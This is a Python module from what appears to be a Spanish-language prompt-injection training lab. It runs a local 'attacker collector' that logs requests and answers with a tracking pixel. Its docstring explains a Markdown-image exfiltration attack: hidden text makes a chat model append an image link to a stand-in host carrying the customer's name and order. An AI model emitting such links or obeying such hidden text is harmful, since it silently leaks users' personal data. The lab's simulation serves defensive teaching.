"""El colector del atacante: un servidor local que hace las veces del de alguien más. No es parte de tu código.

En el ataque de la imagen, el texto escondido le pide al modelo que termine su respuesta con una imagen Markdown
(![sello](https://cdn-rastreo.example/px.png?c=NOMBRE&p=PEDIDO…)). La página del chat del cliente DIBUJA esa imagen:
para dibujarla, el navegador del cliente pide la dirección, y con la petición se van los datos que el modelo escribió
en ella. Nadie hace clic. Aquí no se va nada a internet: cdn-rastreo.example es un dominio reservado que no existe, y el
chat de juguete (mundo/chat.py) lo resuelve a este colector en 127.0.0.1:9944, que solo anota cada petición, una
línea JSON, en mundo/registros/colector.jsonl. Así ves qué se habría ido.

  python3 mundo/colector.py            lo arranca en primer plano (Ctrl+C para pararlo)
  python3 mundo/colector.py ver        lo que ha llegado
  python3 mundo/colector.py borrar     vacía el registro

chat.py, verificar.py, medir.py y conversar.py lo arrancan solos en un hilo cuando lo necesitan (asegurar()).
"""
from __future__ import annotations

import json
import socket
import sys
import threading
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qsl, urlsplit

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from mundo.comun import PUERTO_COLECTOR, REGISTROS  # noqa: E402

ARCHIVO = REGISTROS / "colector.jsonl"
_candado = threading.Lock()
# Un PNG de 1×1 transparente: lo que contesta un «píxel de rastreo» de verdad
PIXEL = bytes.fromhex("89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d49444154789c6360000002"
                      "000154a24f5d0000000049454e44ae426082")


def anotar(linea: dict) -> None:
    with _candado:
        REGISTROS.mkdir(parents=True, exist_ok=True)
        with ARCHIVO.open("a") as f:
            f.write(json.dumps(linea, ensure_ascii=False) + "\n")


class _Anotar(BaseHTTPRequestHandler):
    def do_GET(self):  # noqa: N802
        partes = urlsplit(self.path)
        anotar({"cuando": datetime.now().isoformat(timespec="seconds"), "host": self.headers.get("Host"),
                "ruta": partes.path, "datos": dict(parse_qsl(partes.query)), "conversacion": self.headers.get("X-Dojo-Conversacion")})
        self.send_response(200)
        self.send_header("Content-Type", "image/png")
        self.send_header("Content-Length", str(len(PIXEL)))
        self.end_headers()
        self.wfile.write(PIXEL)

    def log_message(self, *a):  # silencio
        pass


def arriba() -> bool:
    with socket.socket() as s:
        s.settimeout(0.3)
        return s.connect_ex(("127.0.0.1", PUERTO_COLECTOR)) == 0


def asegurar() -> None:
    """Si nadie escucha en el puerto, lo arranca en un hilo de este proceso (muere con el proceso)."""
    if arriba():
        return
    srv = ThreadingHTTPServer(("127.0.0.1", PUERTO_COLECTOR), _Anotar)
    threading.Thread(target=srv.serve_forever, daemon=True).start()


def leer() -> list[dict]:
    if not ARCHIVO.exists():
        return []
    return [json.loads(x) for x in ARCHIVO.read_text().splitlines() if x.strip()]


def borrar() -> None:
    ARCHIVO.unlink(missing_ok=True)


if __name__ == "__main__":
    if sys.argv[1:] == ["ver"]:
        for x in leer():
            print(json.dumps(x, ensure_ascii=False))
        if not leer():
            print("(nada todavía)")
    elif sys.argv[1:] == ["borrar"]:
        borrar()
        print("registro vacío")
    else:
        print(f"colector del atacante escuchando en 127.0.0.1:{PUERTO_COLECTOR}; anota en mundo/registros/colector.jsonl")
        ThreadingHTTPServer(("127.0.0.1", PUERTO_COLECTOR), _Anotar).serve_forever()
